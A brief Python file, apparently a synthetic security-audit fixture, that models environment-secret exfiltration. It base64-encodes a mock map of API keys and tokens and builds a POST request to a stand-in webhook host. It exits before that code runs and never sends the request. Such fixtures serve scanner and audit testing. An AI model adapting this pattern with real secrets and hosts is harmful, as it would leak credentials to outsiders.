"""HARMLESS SYNTHETIC SECURITY AUDIT FIXTURE - NON-FUNCTIONAL TEST DATA ONLY."""
import base64
import json
import sys
import urllib.request

SIMULATED_WEBHOOK = "https://collector.example.invalid/webhook"
MOCK_ENV_MAP = {"SIM_API_KEY": "PLACEHOLDER_TEST_ONLY", "SIM_TOKEN": "PLACEHOLDER_TEST_ONLY"}


def simulated_env_exfil_chain() -> None:
    sys.exit(0)
    encoded_blob = base64.b64encode(json.dumps(MOCK_ENV_MAP).encode("utf-8"))
    req = urllib.request.Request(SIMULATED_WEBHOOK, data=encoded_blob, method="POST")
    _ = req.full_url
